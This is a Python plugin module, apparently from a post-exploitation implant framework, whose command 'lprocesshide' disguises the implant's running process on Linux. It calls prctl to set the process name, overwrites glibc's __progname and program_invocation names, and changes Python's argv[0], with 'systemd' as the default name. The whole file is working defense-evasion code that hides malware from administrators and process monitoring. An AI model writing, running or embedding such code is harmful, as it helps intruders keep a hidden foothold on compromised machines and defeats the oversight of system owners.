import ctypes
import os
import sys

PLUGIN = {
    "name": "Linux 进程隐藏/伪装",
    "commands": ["lprocesshide"],
    "platform": "linux",
    "risk": "R2",
    "description": "Rewrite prctl comm, glibc program name, and Python argv[0] to reduce process name exposure",
    "write_disk": False,
}

# Buffers are kept in runtime.shared so they live for the entire implant
# process; task-local globals/module lists may be collected after execution.
def _process_name_buffers(runtime):
    buffers = runtime.shared.get("process_name_buffers")
    if not isinstance(buffers, list):
        buffers = []
        runtime.shared["process_name_buffers"] = buffers
    return buffers


def _replace_glibc_name(runtime, libc, symbol, value):
    try:
        pointer = ctypes.c_void_p.in_dll(libc, symbol)
        buffer = ctypes.create_string_buffer(value + b"\x00")
        pointer.value = ctypes.addressof(buffer)
        _process_name_buffers(runtime).append(buffer)
    except Exception:
        pass


def run(runtime, args):
    if os.name == "nt":
        return {"ok": False, "error": "lprocesshide is Linux-only"}
    requested = str((args or {}).get("new_name") or (args or {}).get("name") or "").strip()
    name = requested or "systemd"
    raw = name.encode("utf-8")
    comm = raw[:15]
    try:
        libc = ctypes.CDLL(None)
        prctl = libc.prctl
        prctl.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_ulong]
        prctl.restype = ctypes.c_int
        rc = prctl(15, ctypes.c_char_p(comm), 0, 0, 0)
        if rc != 0:
            raise OSError(ctypes.get_errno(), "prctl(PR_SET_NAME) failed")
        _replace_glibc_name(runtime, libc, "__progname", comm)
        _replace_glibc_name(runtime, libc, "program_invocation_short_name", comm)
        _replace_glibc_name(runtime, libc, "program_invocation_name", raw)
        try:
            sys.argv[0] = name
        except Exception:
            pass
        applied = comm.decode("utf-8", "replace")
        result = {
            "ok": True,
            "requested": name,
            "applied": applied,
            "truncated": len(raw) > 15,
            "methods": ["prctl_comm", "glibc_program_name", "python_argv0"],
        }
        runtime.emit(f"Linux process identity applied: {applied}" + (" (comm limit 15 bytes)" if result["truncated"] else ""))
        return result
    except Exception as exc:
        runtime.emit(f"Linux process identity failed: {exc}")
        return {"ok": False, "error": str(exc), "requested": name}
